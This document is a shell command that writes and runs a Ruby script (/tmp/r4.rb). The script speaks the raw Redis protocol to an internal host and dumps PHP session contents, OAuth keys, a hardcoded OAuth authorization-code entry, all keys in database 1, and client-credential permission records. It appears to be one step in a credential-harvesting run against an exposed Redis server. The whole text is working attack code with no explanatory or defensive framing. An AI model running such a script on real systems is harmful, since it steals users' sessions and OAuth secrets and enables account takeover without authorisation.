cat > /tmp/r4.rb <<'RB'
require "socket"
require "timeout"
H="10.235.174.131"; P=6379
def read_reply(s)
  line = s.gets; return nil if line.nil?
  t = line[0]; v = line[1..].strip
  case t
  when "+" then return v
  when "-" then return "ERR:#{v}"
  when ":" then return v.to_i
  when "$"
    n = v.to_i; return nil if n < 0
    data = s.read(n + 2); return data[0, n]
  when "*"
    n = v.to_i; arr = []; n.times { arr << read_reply(s) }; return arr
  else return line.strip; end
end
def cmd(s, *args)
  s.write("*#{args.size}\r\n" + args.map { |a| "$#{a.to_s.bytesize}\r\n#{a}\r\n" }.join)
  read_reply(s)
end
Timeout.timeout(60) do
  s = TCPSocket.new(H, P)
  puts "== full PHPREDIS_SESSION sample (non-uuid) =="
  v = cmd(s, "GET", "PHPREDIS_SESSION:8ov8cpbqh753orj6v1as99h2o5")
  puts v.to_s[0, 6000]
  puts "== full PHPREDIS_SESSION sample (uuid) =="
  v2 = cmd(s, "GET", "PHPREDIS_SESSION:f7a6bc73-6d4f-484e-b9dd-e2639c330392")
  puts v2.to_s[0, 6000]
  puts "== oauth* keys =="
  r = cmd(s, "SCAN", "0", "MATCH", "oauth*", "COUNT", "500")
  ks = r[1] || []
  puts "oauth keys n=#{ks.size} sample=#{ks.first(10).inspect}"
  ks.first(3).each do |k|
    t = cmd(s, "TYPE", k); ttl = cmd(s, "TTL", k)
    val = t == "string" ? cmd(s, "GET", k) : (t == "hash" ? cmd(s, "HGETALL", k).to_s : (t == "set" ? cmd(s, "SMEMBERS", k).to_s : (t == "zset" ? cmd(s, "ZRANGE", k, "0", "5", "WITHSCORES").to_s : "")))
    puts "OAUTH #{k} type=#{t} ttl=#{ttl} val=#{val.to_s[0, 1500].inspect}"
  end
  puts "== code key sample =="
  ck = "def50200a23d3d1da35bad4afc98b17e0135a4ab1010305ce56b8818d897bc0518d12efebf36034c796f8252cb89e6a590c68a993060f9c6eb3a5e93ee5714d3270dd374719f36e92bc58894f1029480cecd377c82cfaa7c834f9466a67c56502f9b5c100f8e86f44db13a67485c7e816cfd10c9c779544d7d26e167ac6bcc84a28152bebd444cb00a70cc0ac57907979f1de41dd85c4bbe2776aa829cc9d11a9e9b3e72e0aa395fe7c95cfaecb5ee9453ef4ea85d0ea49352598787814412bd3f632cebc7c696f6e1e2163137b9ac9d0a6e6175a37ee8462bb6730ef304b3865849c83b5a3014e8830678c130efb60e35b9a719c1fa53f3a110040611a04421d8f9f0a3de7e6a24bc65864f37271763c3d698e93a5cd37014c97c5f543757d30bb5e95f1f87f5d8049146e90b2b67d42b128a39a10e5d55dae2df784b08505fdb3a9afaddae0d8883977e3e89d94e6116f3127c945089890ff48f0050c8681bbc9c6bbab0d67410dead7f18046371c281402e8cd41f2c83ee925804e0dfa44c237a3fcf53b48f4f0d2c8c52afbc660de85944594a6ed4ae35e63d37f3aa664668f12b699243cf96f3684a70abd04b19c37cd6986ce9e000b9d46c7d2726432ab36b1ee1edef9a657998eca2c4801434c7ee952ef780f6e466499bc546d3457478d66bf137965a5371d8fb5cd4215b414c21ef45d5d9a8b4501953cda6e9a4c759bf5d6d1b4135a7c73e40690a9bb4eed470ea9d216db32a1f6b21cb820da40817c4f55a50c1ff4c6845cd9a4470d7dcd40a020e54b6a5d64aa4935a037d2b07cfdcd46bd425635de5c72366963faa2cf7cc83e24d620f8e9259c82e9f97779e6d1716c55cfb40330cea20aec34565d5f52456d82bd4cb4a646b285019af025b24c363973834903c4805030debc8bbcf56fb41010332d776026971457987fe69d2a0f055adebfbd2e1d96268ee0aaccd939882e3e6e927fdbd14eafa0665223922c516a2ae3b2d41d823e17d078b8f95e9ed02a3e77ae2d53692617d5f18eba236dba8e242d0a4449b2c6d0ba0f4a3cd5d6069c0b6fdc80745f15127d9a5cae4ee3043a22db4b2235af7c1f58a7b44792d9ad1c4dddb08f60251276c0ea81381a94684d60c3260a058d2b6aa23b3e5e8836ced47d72f6e7d95c306105a163ea2eb90be0e974483e004135e069832af0013f758d332c6a168c7552bc76639b77bd33a8e793b2907b6d5a5ada435b39b1afdb7a406c8ca7a7266e974d9a7a78e140300bfe62f7522d7956864e0103937476f4d34e1d41e5008ef94356cf9594d57973cb966a34d5087ffdc65e0394a8022d3687b86f0a84327d09fd55563d69ade1a4ad876d7b761c7afd347d3add816ff5ae5e7b383e70e760e9df439a7960b83d9e77ac610df2c68ab4ef0a8a1b2443b6bad68cd2d58b612d746f997605c72237173e92743a283a3b6e21fb7d316a5b32d06c0d3d7f5336bf7f3f4e1bcfbf5c31971fdecb6d0878de361fbd2f69602db938f81214905c1a4bd5d8690ceacd449b7178d6505027809ac8ebfd4b635ba8a985d351d4a4b4851205faf32e7bee292f56e5d245cd98a73ae53d5985c591791bb6ae9e2c1414d915a5f4e96af28ee259c5f53937c12836f0e16dce71e960a05aed507af591b3d269effbaa7e0b86fea2327bfd0e201c028a1c3f38398e1bab5575bf5699d9cdcf58d17dd0d562e2c5323926487cfea4da54fbea5d06e6fb14b1acfb5b05d56a9ed5fe5f52d191563984efaa0d5718377384841d55fa06aa2a70bb70994a7ec7fec0fdecb6d5119ecbc6d6d515476b4db48476f8fbe0fc0f6e325c251150e8d6f99c929c6ea6203434f0afb72c75337477d5b721abe2f30730a2c958abc3e114c73df1b3498212bdf29deff541aea70d547d357996a8c76070d935eab8446aa38cfb3ade8758c07a6d07e45a4f442a57e709a26c0b7dd2a593ef1e2b9120c63393dd619ac333d811974c7a81b4a29cdf9f7138857dd45026bf71367e21c6cb53675f4e3ca4a710b840ae5d78703f816f57c38c504f598196e8a0f8c22f651559b1b953dc1e3553bfd910082f83ead7ab9957b2dedf00a3dfc9232e6253826e1506ecbfde11eee5c6fb4f8243012cfeeb1b4d3f9d450f2c5d2f72b7e15ec0fc645f4"
  t = cmd(s, "TYPE", ck); ttl = cmd(s, "TTL", ck); v = cmd(s, "GET", ck)
  puts "CODEKEY type=#{t} ttl=#{ttl} val=#{v.to_s[0, 800].inspect}"
  puts "== db1 =="
  puts cmd(s, "SELECT", "1").inspect
  k1 = cmd(s, "KEYS", "*")
  puts "db1 keys=#{k1.inspect}"
  (k1 || []).each { |k| t=cmd(s,"TYPE",k); puts "db1 #{k} type=#{t} val=#{cmd(s,'GET',k).to_s[0,800].inspect}" }
  puts "== client_credentials_permissions sample =="
  r = cmd(s, "SCAN", "0", "MATCH", "client_credentials_permissions*", "COUNT", "50")
  ks2 = r[1] || []
  puts "ccp n=#{ks2.size} sample=#{ks2.first(3).inspect}"
  if ks2[0]; t=cmd(s,"TYPE",ks2[0]); puts "ccp val type=#{t} ttl=#{cmd(s,'TTL',ks2[0])} val=#{cmd(s,'GET',ks2[0]).to_s[0,600]}"; end
  s.close
end
RB
timeout 50 ruby /tmp/r4.rb
